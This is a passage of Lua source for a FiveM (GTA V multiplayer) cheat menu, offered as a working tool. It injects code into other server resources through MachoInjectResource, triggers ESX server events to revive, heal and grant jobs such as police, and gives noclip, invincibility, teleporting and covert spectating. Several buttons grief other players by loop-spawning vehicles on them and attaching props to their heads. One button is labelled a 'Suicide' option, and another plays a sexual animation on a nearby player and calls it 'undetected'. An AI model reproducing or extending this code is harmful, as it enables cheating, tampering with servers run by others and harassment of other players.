                    isOrbiting = false
                end
                Wait(50)
            end
        end)
        
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Orbiting around ' .. selectedPlayerName .. ' for 10 seconds'})
        end)
    else
        pcall(function()
            TriggerEvent(Notification_Event, {type = 'error', msg = 'No player selected'})
        end)
    end
end)

local Noclip_Keybind = false
local Noclip_Toggle = false
local Noclip_Function = [[
    local player_noclip = false
    local noclip = false
    local noclip_state = false
    local noclip_speed = 1.5
    local noclip_key = 'G'
    local control = 47
    local noclip_listen_thread_running = false
    local noclip_listen_thread_stop = false
    local lastSkydiveCheck = 0
    local noclip_control_lists = {
        ["A"] = 34, ["B"] = 29, ["C"] = 26, ["D"] = 35, ["E"] = 38, ["F"] = 23, ["G"] = 47, ["H"] = 74, ["I"] = 178, ["J"] = 177, ["K"] = 311, ["L"] = 182, ["M"] = 244, ["N"] = 249, 
        ["O"] = 243, ["P"] = 199, ["Q"] = 44, ["R"] = 45, ["S"] = 33, ["T"] = 245, ["U"] = 303, ["V"] = 0, ["W"] = 32, ["X"] = 73, ["Y"] = 246, ["Z"] = 20,
        ["1"] = 157, ["2"] = 158, ["3"] = 160, ["4"] = 164, ["5"] = 165, ["6"] = 159, ["7"] = 161, ["8"] = 162, ["9"] = 163, ["0"] = 160,
        ["F1"] = 288, ["F2"] = 289, ["F3"] = 170, ["F4"] = 168, ["F5"] = 166, ["F6"] = 167, ["F7"] = 169, ["F8"] = 56, ["F9"] = 57, ["F10"] = 58, ["F11"] = 344, ["F12"] = 345,
        ["ESC"] = 322, ["TAB"] = 37, ["SHIFT"] = 21, ["CTRL"] = 36, ["ALT"] = 19, ["SPACE"] = 22, ["BACKSPACE"] = 177, ["ENTER"] = 18, ["DELETE"] = 178, ["ARROWUP"] = 172, 
        ["ARROWDOWN"] = 173, ["ARROWLEFT"] = 174, ["ARROWRIGHT"] = 175, ["PAGEUP"] = 10, ["PAGEDOWN"] = 11, ["HOME"] = 213, ["INSERT"] = 121, ["CAPSLOCK"] = 137, 
        ["LEFTSHIFT"] = 21, ["RIGHTSHIFT"] = 21, ["LEFTCTRL"] = 36, ["RIGHTCTRL"] = 36, ["LEFTALT"] = 19, ["RIGHTALT"] = 19
    }

    CreateThread(function()
        while true do
            local sleep = 500
            if player_noclip then
                sleep = 0
                local ped = PlayerPedId()
                local pos = GetEntityCoords(ped)
                local camRot = GetGameplayCamRot(2)
                local heading = math.rad(camRot.z)
                local pitch = math.rad(camRot.x)
                local forward = vector3(-math.sin(heading) * math.cos(pitch), math.cos(heading) * math.cos(pitch), math.sin(pitch))
                local right = vector3(forward.y, -forward.x, 0.0)
                local up = vector3(0.0, 0.0, 1.0)
                local speed = noclip_speed
                if IsControlPressed(0, 32) then pos = pos + forward * speed end
                if IsControlPressed(0, 33) then pos = pos - forward * speed end
                if IsControlPressed(0, 34) then pos = pos - right * speed end
                if IsControlPressed(0, 35) then pos = pos + right * speed end
                if IsControlPressed(0, 44) then pos = pos + up * speed end
                if IsControlPressed(0, 38) then pos = pos - up * speed end
                SetEntityCoordsNoOffset(ped, pos.x, pos.y, pos.z, true, true, true)
                SetEntityHeading(ped, camRot.z)
                local time = GetGameTimer()
                if not IsPedInParachuteFreeFall(ped) and (time - lastSkydiveCheck > 1000) then
                    TaskSkyDive(ped)
                    lastSkydiveCheck = time
                end
            end
            Wait(sleep)
        end
    end)

    RegisterNetEvent(']] ..noclip_event.. [[', function(state)
        local player = PlayerPedId()
        player_noclip = state
        if state then
            SetEntityCollision(player, false, false)
            SetEveryoneIgnorePlayer(PlayerId(), true)
            TriggerEvent(']] ..Notification_Event.. [[', {type = 'success', msg = 'Noclip Enabled'})
        else
            SetEntityCollision(player, true, true)
            SetEveryoneIgnorePlayer(PlayerId(), false)
            ClearPedTasksImmediately(player)
            TriggerEvent(']] ..Notification_Event.. [[', {type = 'error', msg = 'Noclip Disabled'})
        end
    end)

    RegisterNetEvent(']] ..noclip_speed_event.. [[', function(speed)
        noclip_speed = speed
    end)

    RegisterNetEvent(']] ..noclip_state_event.. [[', function(state)
        noclip_state = state
    end)

    RegisterNetEvent(']] ..noclip_bind_event.. [[', function(new_key)
        noclip_key = string.upper(new_key or "G")
        control = noclip_control_lists[noclip_key] or 47
        noclip_listen_thread_stop = true
        while noclip_listen_thread_running do Wait(10) end
        noclip_listen_thread_stop = false
        if control then
            noclip_listen_thread_running = true
            CreateThread(function()
                while not noclip_listen_thread_stop do
                    local sleep = 500
                    if noclip_state then
                        sleep = 1
                        if IsControlJustPressed(0, control) then
                            TriggerEvent(']] ..noclip_event.. [[', not player_noclip)
                        end
                    end
                    Wait(sleep)
                end
                noclip_listen_thread_running = false
            end)
        else
            TriggerEvent(']] ..Notification_Event.. [[', {type = 'error', msg = "Invalid key input: " .. tostring(new_key)})
        end
    end)
]]

MachoInjectResource('any', Noclip_Function)
Wait(100)

Noclip_Bind_Key = MachoMenuInputbox(Tab1Group1, "Noclip Key", "G")

MachoMenuCheckbox(Tab1Group1, "Noclip",
    function()
        Noclip_Toggle = true
        TriggerEvent(noclip_event, true)
        TriggerEvent(noclip_state_event, true)
    end,
    function()
        Noclip_Toggle = false
        TriggerEvent(noclip_event, false)
        TriggerEvent(noclip_state_event, false)
    end
)

MachoMenuButton(Tab1Group1, "Set Noclip Keybind", function()
    local LocatedText = MachoMenuGetInputbox(Noclip_Bind_Key)
    if not Noclip_Toggle then TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable noclip before setting keybind!'}) return end
    if LocatedText and LocatedText ~= "" then
        Noclip_Keybind = true
        TriggerEvent(noclip_event, false)
        TriggerEvent(noclip_bind_event, LocatedText)
        TriggerEvent(Notification_Event, {type = 'success', msg = "Noclip keybind updated to: " .. LocatedText})
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Please enter a valid key.'})
    end
end)

MenuSliderHandle = MachoMenuSlider(Tab1Group1, "Noclip Speed", 10, 0, 100, "%", 0, function(Value)
    local newSpeed = Value / 10.0
    TriggerEvent(noclip_speed_event, newSpeed)
end)

local function Round(value, numDecimalPlaces)
    local mult = 10^(numDecimalPlaces or 0)
    return math.floor(value * mult + 0.5) / mult
end

local advInvincible = false
function AdvancedInvincibilityLoop()
    CreateThread(function()
        while advInvincible do
            local ped = PlayerPedId()
            SetEntityInvincible(ped, true)
            SetPedCanRagdoll(ped, false)
            SetPedSuffersCriticalHits(ped, false)
            SetEntityProofs(ped, true, true, true, true, true, true, true, true)
            ClearPedBloodDamage(ped)
            ResetPedVisibleDamage(ped)
            SetPlayerInvincible(PlayerId(), true)
            Wait(100)
        end
        -- Restore normal state
        local ped = PlayerPedId()
        SetEntityInvincible(ped, false)
        SetPedCanRagdoll(ped, true)
        SetPedSuffersCriticalHits(ped, true)
        SetEntityProofs(ped, false, false, false, false, false, false, false, false)
        SetPlayerInvincible(PlayerId(), false)
    end)
end

-- Super Jump Feature
local superJumpEnabled = false
function SuperJumpLoop()
    CreateThread(function()
        while superJumpEnabled do
            SetSuperJumpThisFrame(PlayerId())
            Wait(0)
        end
    end)
end

MachoMenuCheckbox(Tab1Group1, "Super Jump",
    function() superJumpEnabled = true SuperJumpLoop() TriggerEvent(Notification_Event, { type = 'success', msg = 'Super Jump Enabled' }) end,
    function() superJumpEnabled = false TriggerEvent(Notification_Event, { type = 'error', msg = 'Super Jump Disabled' }) end
)

-- Infinite Stamina Feature
local infiniteStaminaEnabled = false
function InfiniteStaminaLoop()
    CreateThread(function()
        while infiniteStaminaEnabled do
            local ped = PlayerPedId()
            RestorePlayerStamina(PlayerId(), 1.0)
            Wait(100)
        end
    end)
end

MachoMenuCheckbox(Tab1Group1, "Infinite Stamina",
    function() infiniteStaminaEnabled = true InfiniteStaminaLoop() TriggerEvent(Notification_Event, { type = 'success', msg = 'Infinite Stamina Enabled' }) end,
    function() infiniteStaminaEnabled = false TriggerEvent(Notification_Event, { type = 'error', msg = 'Infinite Stamina Disabled' }) end
)

MachoMenuCheckbox(Tab1Group1, "Advanced Invincibility",
    function() advInvincible = true AdvancedInvincibilityLoop() TriggerEvent(Notification_Event, { type = 'success', msg = 'Advanced Invincibility Enabled' }) end,
    function() advInvincible = false TriggerEvent(Notification_Event, { type = 'error', msg = 'Advanced Invincibility Disabled' }) end
)

MachoMenuButton(Tab3Group2, "Explode Player", function()
    local ped = PlayerPedId()
    AddExplosion(GetEntityCoords(ped), 2, 10.0, true, false, 1.0)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Boom!' })
end)

MachoMenuButton(Tab3Group2, "Launch Player", function()
    local ped = PlayerPedId()
    ApplyForceToEntity(ped, 1, 0.0, 0.0, 1000.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Launched!' })
end)

MachoMenuButton(Tab3Group2, "Ragdoll Player", function()
    local ped = PlayerPedId()
    SetPedToRagdoll(ped, 5000, 5000, 0, false, false, false)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Ragdoll!' })
end)

local spawnAllLoop = false
local spawnAllInput = MachoMenuInputbox(Tab2Group2, "Car Model (All Players Except Self)", "Neon")
local spawnThread = nil

function LoadVehicleModelAdv(model)
    RequestModel(model)
    local timeout = 0
    while not HasModelLoaded(model) and timeout < 100 do
        Wait(50)
        timeout = timeout + 1
    end
    return HasModelLoaded(model)
end

function SpawnVehiclesForOtherPlayers(model)
    local myPed = PlayerPedId()
    local playerList = GetActivePlayers()
    
    for _, playerId in ipairs(playerList) do
        local ped = GetPlayerPed(playerId)
        if DoesEntityExist(ped) and ped ~= myPed then
            local pos = GetEntityCoords(ped)
            local heading = GetEntityHeading(ped)

            for i = 1, 3 do
                local vehicle = CreateVehicle(model, pos.x, pos.y, pos.z + 2 + math.random(0,2), heading, true, false)
                if DoesEntityExist(vehicle) then
                    if SetEntityAsNoLongerNeeded then SetEntityAsNoLongerNeeded(vehicle) end
                    if SetVehicleOnGroundProperly then SetVehicleOnGroundProperly(vehicle) end
                    if SetEntityAlpha then SetEntityAlpha(vehicle, 255, false) end
                end
                Citizen.Wait(200)
            end
        end
    end
end

function StartSpawnAllLoop()
    if spawnThread then return end
    spawnThread = CreateThread(function()
        local model = MachoMenuGetInputbox(spawnAllInput)
        if not model or not LoadVehicleModelAdv(model) then
            TriggerEvent(Notification_Event, { type = 'error', msg = 'Invalid or unloaded model!' })
            spawnAllLoop = false
            spawnThread = nil
            return
        end

        while spawnAllLoop do
            SpawnVehiclesForOtherPlayers(model)
            Citizen.Wait(100)
        end

        spawnThread = nil
    end)
end

MachoMenuCheckbox(Tab2Group2, "Loop Spawn Car for All Players",
    function()
        spawnAllLoop = true
        StartSpawnAllLoop()
        TriggerEvent(Notification_Event, { type = 'success', msg = 'UNLI spawn enabled!' })
    end,
    function()
        spawnAllLoop = false
        TriggerEvent(Notification_Event, { type = 'error', msg = 'UNLI spawn disabled!' })
    end
)

MachoMenuButton(Tab2Group2, "Spawn Car for All Players (Once)", function()
    local model = MachoMenuGetInputbox(spawnAllInput)
    if model and LoadVehicleModelAdv(model) then
        local playerList = GetActivePlayers()
        for _, playerId in ipairs(playerList) do
            local ped = GetPlayerPed(playerId)
            if DoesEntityExist(ped) then
                local pos = GetEntityCoords(ped)
                local heading = GetEntityHeading(ped)
                local vehicle = CreateVehicle(model, pos.x, pos.y, pos.z + 4 + math.random(0,2), heading, true, false)
                if DoesEntityExist(vehicle) then
                    if SetEntityAsNoLongerNeeded then SetEntityAsNoLongerNeeded(vehicle) end
                    if SetVehicleOnGroundProperly then SetVehicleOnGroundProperly(vehicle) end
                    if SetEntityAlpha then SetEntityAlpha(vehicle, 255, false) end
                end
            end
        end
        TriggerEvent(Notification_Event, { type = 'success', msg = 'Spawned car for all players!' })
    else
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Invalid or unloaded model!' })
    end
end)

MachoMenuButton(Tab3Group2, "Safe Sex Animation (Nearby Player)", function()
    Citizen.CreateThread(function()
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local players = GetActivePlayers()
        local nearestPlayer = nil
        local nearestDistance = -1
        for _, playerId in ipairs(players) do
            local targetPed = GetPlayerPed(playerId)
            if targetPed ~= playerPed then
                local targetCoords = GetEntityCoords(targetPed)
                local dist = #(playerCoords - targetCoords)
                if nearestDistance == -1 or dist < nearestDistance then
                    nearestDistance = dist
                    nearestPlayer = targetPed
                end
            end
        end
        if nearestPlayer and nearestDistance < 10.0 then
            local animDict = "anim@mp_player_intupper_bum"
            local animName = "idle_a"
            RequestAnimDict(animDict)
            while not HasAnimDictLoaded(animDict) do Citizen.Wait(10) end
            TaskPlayAnim(playerPed, animDict, animName, 8.0, -8, -1, 49, 0, false, false, false)
            Citizen.Wait(math.random(500, 1500))
            if math.random() > 0.5 then
                TriggerEvent(Notification_Event, { type = 'inform', msg = 'Have safe sex (undetected)!' })
            end
        else
            if math.random() > 0.5 then
                TriggerEvent(Notification_Event, { type = 'error', msg = 'No nearby players to have safe sex with.' })
            end
        end
    end)
end)

-- Spectate Player (Tab1Group1)
local spectateTarget = 0
SpectateInput = MachoMenuInputbox(Tab1Group1, "Spectate Player ID", "1")
MachoMenuButton(Tab1Group1, "Spectate Player", function()
    local id = tonumber(MachoMenuGetInputbox(SpectateInput))
    if id then
        spectateTarget = id
        NetworkSetInSpectatorMode(true, GetPlayerPed(spectateTarget))
        TriggerEvent(Notification_Event, { type = 'inform', msg = 'Spectating player ' .. id })
    else
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Invalid player ID!' })
    end
end)
MachoMenuButton(Tab1Group1, "Stop Spectate", function()
    NetworkSetInSpectatorMode(false, PlayerPedId())
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Stopped spectating.' })
end)

-- Teleport Options (Tab1Group1)
TeleportIdInput = MachoMenuInputbox(Tab1Group1, "Teleport to Player ID", "1")
MachoMenuButton(Tab1Group1, "Teleport to Player", function()
    local id = tonumber(MachoMenuGetInputbox(TeleportIdInput))
    if id then
        local targetPed = GetPlayerPed(id)
        local coords = GetEntityCoords(targetPed)
        SetEntityCoords(PlayerPedId(), coords.x, coords.y, coords.z, false, false, false, false)
        TriggerEvent(Notification_Event, { type = 'inform', msg = 'Teleported to player ' .. id })
    else
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Invalid player ID!' })
    end
end)

MachoMenuButton(Tab1Group1, "Teleport to WazeBank", function()
    SetEntityCoords(PlayerPedId(), 246.64, 220.64, 106.29, false, false, false, false)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Teleported to WazeBank!' })
end)
MachoMenuButton(Tab1Group1, "Teleport to Mount Chiliad", function()
    SetEntityCoords(PlayerPedId(), 501.53, 5593.86, 796.23, false, false, false, false)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Teleported to Mount Chiliad!' })
end)
MachoMenuButton(Tab1Group1, "Teleport to Airport", function()
    SetEntityCoords(PlayerPedId(), -1034.6, -2733.6, 13.8, false, false, false, false)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Teleported to Airport!' })
end)
MachoMenuButton(Tab1Group1, "Teleport to Legion Square", function()
    SetEntityCoords(PlayerPedId(), 215.76, -810.12, 30.73, false, false, false, false)
    TriggerEvent(Notification_Event, { type = 'inform', msg = 'Teleported to Legion Square!' })
end)


local antiHeadshotEnabled = false
CreateThread(function()
    while true do
        Wait(1000)
        if antiHeadshotEnabled then
            local ped = PlayerPedId()
            SetPedComponentVariation(ped, 0, 0, 0, 2)
            SetPedSuffersCriticalHits(ped, false)
        else
            local ped = PlayerPedId()
            SetPedSuffersCriticalHits(ped, true)
        end
    end
end)

MachoMenuCheckbox(Tab1Group1, "Anti Headshot",
    function()
        antiHeadshotEnabled = true
        TriggerEvent(Notification_Event, { type = 'success', msg = 'Anti Headshot Enabled' })
    end,
    function()
        antiHeadshotEnabled = false
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Anti Headshot Disabled' })
    end
)

local absorbDamageEnabled = false
local absorbAmount = 20.0

CreateThread(function()
    while true do
        local sleep = 500
        if absorbDamageEnabled then
            sleep = 0
            local ped = PlayerPedId()
            if HasEntityBeenDamagedByAnyPed(ped) or HasEntityBeenDamagedByAnyObject(ped) or HasEntityBeenDamagedByAnyVehicle(ped) then
                local maxHealth = GetEntityMaxHealth(ped)
                local currentHealth = GetEntityHealth(ped)
                local damageTaken = maxHealth - currentHealth
                if damageTaken > 0 then
                    local absorbed = math.min(damageTaken, absorbAmount)
                    local finalDamage = damageTaken - absorbed
                    local newHealth = maxHealth - finalDamage
                    SetEntityHealth(ped, newHealth)
                    ClearEntityLastDamageEntity(ped)
                end
            end
        end
        Wait(sleep)
    end
end)

MachoMenuSlider(Tab1Group1, "Absorb Amount", absorbAmount, 0.0, 100.0, "HP", 0, function(value) absorbAmount = value end)
MachoMenuCheckbox(Tab1Group1, "Absorb Damage",
    function()
        absorbDamageEnabled = true
        TriggerEvent(Notification_Event, { type = 'success', msg = 'Damage Absorption Enabled' })
    end,
    function()
        absorbDamageEnabled = false
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Damage Absorption Disabled' })
    end
)

local noFallDamage = false
CreateThread(function()
    while true do
        if noFallDamage then
            local ped = PlayerPedId()
            SetPedCanRagdoll(ped, false)
            SetEntityProofs(ped, false, false, false, true, false, false, false, false)
            if IsPedFalling(ped) or IsPedRagdoll(ped) then
                SetEntityHealth(ped, GetEntityHealth(ped) + 1)
            end
        else
            Wait(500)
        end
        Wait(0)
    end
end)

-- Add this to your Props tab (Tab6Group1) using MachoMenuButton

MachoMenuButton(Tab6Group1, "Spawn TV On All Players (Head)", function()
    CreateThread(function()
        local tvModel = GetHashKey("prop_coffin_01")
        RequestModel(tvModel)
        local timeout = 0
        while not HasModelLoaded(tvModel) and timeout < 100 do
            Wait(10)
            timeout = timeout + 1
        end
        if HasModelLoaded(tvModel) then
            local spawnedCount = 0
            for _, playerId in ipairs(GetActivePlayers()) do
                local playerPed = GetPlayerPed(playerId)
                if DoesEntityExist(playerPed) then
                    local headBone = GetPedBoneIndex(playerPed, 12844) -- Head bone
                    local prop = CreateObject(tvModel, 0.0, 0.0, 0.0, true, false, false)
                    if DoesEntityExist(prop) then
                        AttachEntityToEntity(prop, playerPed, headBone, 0.1, 0.075, 0.0, 0.0, 270.0, 180.0, true, true, false, true, 1, true)
                        spawnedCount = spawnedCount + 1
                    end
                end
            end
            MachoMenuNotification("Props", "Spawned TV on " .. spawnedCount .. " players")
        else
            MachoMenuNotification("Props", "Failed to load TV model")
        end
    end)
end)

MachoMenuCheckbox(Tab1Group1, "No Fall Damage",
    function()
        noFallDamage = true
        TriggerEvent(Notification_Event, { type = 'success', msg = 'No Fall Damage Enabled' })
    end,
    function()
        noFallDamage = false
        local ped = PlayerPedId()
        SetPedCanRagdoll(ped, true)
        SetEntityProofs(ped, false, false, false, false, false, false, false, false)
        TriggerEvent(Notification_Event, { type = 'error', msg = 'No Fall Damage Disabled' })
    end
)

MachoMenuCheckbox(Tab1Group1, "Fast Run",
    function()
        SetPedMoveRateOverride(PlayerId(), 5.0)
        SetRunSprintMultiplierForPlayer(PlayerId(), 1.2)
        TriggerEvent(Notification_Event, { type = 'success', msg = 'Fast Run Enabled' })
    end,
    function()
        SetPedMoveRateOverride(PlayerId(), 1.0)
        SetRunSprintMultiplierForPlayer(PlayerId(), 1.0)
        TriggerEvent(Notification_Event, { type = 'error', msg = 'Fast Run Disabled' })
    end
)

Wait(100)

MachoMenuButton(Tab1Group1, "Revive", function()
    local PlayerPed = PlayerPedId()
    local coords = GetEntityCoords(PlayerPed)
    local formattedCoords = {x = Round(coords.x, 1), y = Round(coords.y, 1), z = Round(coords.z, 1)}
    SetEntityCoordsNoOffset(PlayerPed, coords.x, coords.y, coords.z, false, false, false)
    local heading = GetEntityHeading(PlayerPed)  -- Define heading variable
    NetworkResurrectLocalPlayer(coords.x, coords.y, coords.z, heading, true, false)
    SetPlayerInvincible(PlayerPed, false)
    ClearPedBloodDamage(PlayerPed)
    MachoInjectResource('any', [[
        TriggerServerEvent('esx:onPlayerSpawn')
        TriggerEvent('esx:onPlayerSpawn')
        TriggerEvent('playerSpawned')
        local playerPed = PlayerPedId()
        SetEntityHealth(playerPed, GetEntityMaxHealth(playerPed))
        TriggerEvent('esx_ambulance:revive')
    ]])
end)

MachoMenuButton(Tab1Group1, "FT NI MANTO", function()
    MachoInjectResource(resource_selected, [[
        local playerPed = PlayerPedId()
        SetEntityHealth(playerPed, GetEntityMaxHealth(playerPed))
        TriggerEvent('esx_status:set', 'thirst', 99999999)
        TriggerEvent('esx_status:set', 'hunger', 9999999)
        TriggerServerEvent('ESX:Status:AddHunger', 100)
        TriggerServerEvent('ESX:Status:AddThirst', 100)
        TriggerServerEvent('ESX:Status:RemoveStress', 100)
        TriggerServerEvent('hud:server:RelieveStress', 100)
    ]])
    TriggerEvent(Notification_Event, {type = 'inform', msg = 'Successfully Healed!'})
end)

MachoMenuButton(Tab1Group1, "Suicide", function()
    local playerPed = PlayerPedId()
    if IsEntityDead(playerPed) then return end
    RequestAnimDict("mp_suicide")
    while not HasAnimDictLoaded("mp_suicide") do Wait(10) end
    TaskPlayAnim(playerPed, "mp_suicide", "pistol", 8.0, -8.0, -1, 0, 0, false, false, false)
    Wait(2500)
    SetEntityHealth(playerPed, 0)
    TriggerEvent(Notification_Event, {type = 'inform', msg = 'You have taken your own life.'})
end)

MachoMenuButton(Tab1Group1, "Open Clothing Menu", function()
    TriggerEvent('illenium-appearance:client:openClothingShopMenu', true)
    TriggerEvent(Notification_Event, {type = 'inform', msg = 'Opening clothing menu...'})
end)

JobInputHandle = MachoMenuInputbox(Tab1Group1, "Job Name", "police")

local currentGrade = 0
GradeSliderHandle = MachoMenuSlider(Tab1Group1, "Job Grade", 0, 0, 10, "", 0, function(value)
    currentGrade = value
end)

MachoMenuButton(Tab1Group1, "Set Job", function()
    local jobName = MachoMenuGetInputbox(JobInputHandle)
    local grade = currentGrade or 0
    
    if jobName and jobName ~= "" then
        TriggerEvent('esx:setJob', {
            name = jobName,
            label = jobName:gsub("^%l", string.upper),
            grade = grade,
            grade_name = jobName:gsub("^%l", string.upper),
            grade_label = jobName:gsub("^%l", string.upper),
            isboss = grade >= 5
        })
        MachoMenuNotification("Job Manager", "Job set to: " .. jobName .. " (Grade: " .. grade .. ")")
    else
        MachoMenuNotification("Job Manager", "Please enter a valid job name!")
    end
end)

-- Quick job buttons
MachoMenuButton(Tab1Group1, "Police Job", function()
    TriggerEvent('esx:setJob', {
        name = "police",
        label = "Police",
        grade = 1,
        grade_name = "Officer",
        grade_label = "Officer",
        isboss = false
    })
    MachoMenuNotification("Job Manager", "Set job to Police")
end)

MachoMenuButton(Tab1Group1, "Mechanic Job", function()
    TriggerEvent('esx:setJob', {
        name = "mechanic",
        label = "Mechanic",
        grade = 1,
        grade_name = "Mechanic",
        grade_label = "Mechanic",
        isboss = false
    })
    MachoMenuNotification("Job Manager", "Set job to Mechanic")
end)

MachoMenuButton(Tab1Group1, "Unemployed", function()
    TriggerEvent('esx:setJob', {
        name = "unemployed",
        label = "Unemployed",
        grade = 0,
        grade_name = "Unemployed",
        grade_label = "Unemployed",
        isboss = false
    })
    MachoMenuNotification("Job Manager", "Set job to Unemployed")
end)

Radio_Freq_Input = MachoMenuInputbox(Tab1Group1, "Radio Frequency", "Example: 6.9")
MachoMenuButton(Tab1Group1, "Connect Radio Frequency", function()
    local Input_Value = MachoMenuGetInputbox(Radio_Freq_Input)
    local frequency = tonumber(Input_Value)
    if frequency then
        local Radio_Function = [[
            setRadioChannel(]] .. frequency .. [[)
            setVoiceProperty("radioEnabled", true)
            print("Joined frequency: ]] .. frequency .. [[")
        ]]
        MachoInjectResource('pma-voice', Radio_Function)
    else
        print("[ERROR] Invalid radio frequency. Must be a number.")
    end
end)

MachoMenuButton(Tab1Group1, "Leave Radio Frequency", function()
    MachoInjectResource('pma-voice', [[
        setRadioChannel(0)
        setVoiceProperty("radioEnabled", false)
    ]])
end)

-- Global variables
rainbowEnabled = false
rainbowHeadlightsEnabled = false

-- Unified rainbow function for both body and headlights
function StartRainbowEffect()
    CreateThread(function()
        while rainbowEnabled do
            local playerPed = PlayerPedId()
            local vehicle = GetVehiclePedIsIn(playerPed, false)
            
            if vehicle and vehicle ~= 0 then
                -- Rainbow body color
                local r = math.random(0, 255)
                local g = math.random(0, 255)
                local b = math.random(0, 255)
                SetVehicleCustomPrimaryColour(vehicle, r, g, b)
                SetVehicleCustomSecondaryColour(vehicle, r, g, b)
                
                -- Rainbow headlights (if enabled)
                if rainbowHeadlightsEnabled and IsVehicleEngineOn(vehicle) then
                    local colorIndex = math.random(0, 12)
                    ToggleVehicleMod(vehicle, 22, true)
                    SetVehicleHeadlightsColour(vehicle, colorIndex)
                end
            end
            Wait(100) -- Adjust timing as needed
        end
    end)
end

function ToggleVehicleDoorsAndTrunk()
    local playerPed = PlayerPedId()
    if IsPedInAnyVehicle(playerPed, false) then
        local vehicle = GetVehiclePedIsIn(playerPed, false)
        
        -- Remove all 4 doors
        SetVehicleDoorBroken(vehicle, 0, true) -- Front Left
        SetVehicleDoorBroken(vehicle, 1, true) -- Front Right  
        SetVehicleDoorBroken(vehicle, 2, true) -- Back Left
        SetVehicleDoorBroken(vehicle, 3, true) -- Back Right
        
        -- Open trunk
        SetVehicleDoorOpen(vehicle, 5, false, false) -- Trunk
        
        MachoMenuNotification("Vehicle Mod", "Doors removed, trunk opened")
    else
        MachoMenuNotification("Vehicle Mod", "You must be in a vehicle")
    end
end

MachoMenuButton(Tab2Group1, "Remove 4 Doors + Open Trunk", function()
    ToggleVehicleDoorsAndTrunk()
end)

MachoMenuCheckbox(Tab2Group1, "Rainbow Vehicle",  
    function()
        rainbowEnabled = true
        StartRainbowEffect()
    end,
    function()
        rainbowEnabled = false
    end
)

MachoMenuCheckbox(Tab2Group1, "Rainbow Headlights",  
    function()
        rainbowHeadlightsEnabled = true
        if not rainbowEnabled then
            rainbowEnabled = true
            StartRainbowEffect()
        end
    end,
    function()
        rainbowHeadlightsEnabled = false
    end
)

MachoMenuCheckbox(Tab2Group1, "Rainbow Headlights", 
    function() rainbowHeadlightsEnabled = true RainbowHeadlightLoop() end,
    function() rainbowHeadlightsEnabled = false end
)

local tireSmokeEnabled = false
function RainbowTireSmokeLoop()
    CreateThread(function()
        while tireSmokeEnabled do
            local ped = PlayerPedId()
            local vehicle = GetVehiclePedIsIn(ped, false)
            if vehicle and vehicle ~= 0 then
                local r = math.random(0, 255)
                local g = math.random(0, 255)
                local b = math.random(0, 255)
                SetVehicleTyreSmokeColor(vehicle, r, g, b)
            end
            Wait(100)
        end
    end)
end

MachoMenuCheckbox(Tab2Group1, "Rainbow Tire Smoke", 
    function() tireSmokeEnabled = true RainbowTireSmokeLoop() end,
    function() tireSmokeEnabled = false end
)

local bunnyHopEnabled = false
function BunnyHopLoop()
    CreateThread(function()
        local hopKey = 22
        local hopForce = 8.0
        local hopCooldown = 1000
        local lastHop = 0
        while bunnyHopEnabled do
            Wait(0)
            local player = PlayerPedId()
            if IsPedInAnyVehicle(player, false) then
                local vehicle = GetVehiclePedIsIn(player, false)
                if IsControlJustPressed(0, hopKey) then
                    local now = GetGameTimer()
                    if now - lastHop >= hopCooldown then
                        local vx, vy, vz = table.unpack(GetEntityVelocity(vehicle))
                        ApplyForceToEntity(vehicle, 1, 0.0, 0.0, hopForce, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
                        SetEntityVelocity(vehicle, vx, vy, vz + hopForce)
                        lastHop = now
                    end
                end
            end
        end
    end)
end

MachoMenuCheckbox(Tab2Group1, "Bunnyhop Vehicle", 
    function() bunnyHopEnabled = true BunnyHopLoop() TriggerEvent(Notification_Event, {type = 'inform', msg = "Press (SPACE) to BunnyHop"}) end,
    function() bunnyHopEnabled = false end
)

local underwaterDriveEnabled = false
function UnderwaterDriveLoop()
    CreateThread(function()
        while underwaterDriveEnabled do
            if IsPedInAnyVehicle(PlayerPedId(-1), true) then
                SetPedDiesInWater(PlayerPedId(-1), false)
                SetVehicleEngineOn(GetVehiclePedIsUsing(PlayerPedId(-1)), true, true, true)
                SetVehicleLights(GetVehiclePedIsUsing(PlayerPedId(-1)), 2)
            end
            Wait(0)
        end
    end)
end

MachoMenuCheckbox(Tab2Group1, "Underwater Vehicle", 
    function() underwaterDriveEnabled = true UnderwaterDriveLoop() TriggerEvent(Notification_Event, {type = 'inform', msg = "You can now drive underwater"}) end,
    function() underwaterDriveEnabled = false end
)

local driftMode = false
function ToggleDrift()
    local ped = PlayerPedId()
    local vehicle = GetVehiclePedIsIn(ped, false)
    if vehicle and vehicle ~= 0 then
        driftMode = not driftMode
        SetVehicleReduceGrip(vehicle, driftMode)
    end
end

MachoMenuCheckbox(Tab2Group1, "Drift Mode", function() ToggleDrift() end, function() ToggleDrift() end)

local superBrakesEnabled = false
function ToggleSuperBrakes()
    superBrakesEnabled = not superBrakesEnabled
    if superBrakesEnabled then
        CreateThread(function()
            while superBrakesEnabled do
                local ped = PlayerPedId()
                local vehicle = GetVehiclePedIsIn(ped, false)
                if vehicle and vehicle ~= 0 and IsControlPressed(0, 33) then
                    SetEntityVelocity(vehicle, 0.0, 0.0, 0.0)
                end
                Wait(0)
            end
        end)
    end
end

MachoMenuCheckbox(Tab2Group1, "Super Brakes",
    function() ToggleSuperBrakes() TriggerEvent(Notification_Event, {type = 'inform', msg = 'Press (S) to brake'}) end,
    function() ToggleSuperBrakes() end
)

Wait(100)

-- Safe Spawn Toggle
MachoMenuCheckbox(Tab2Group1, "Safe Spawn Mode", 
    function()
        safeSpawnEnabled = true
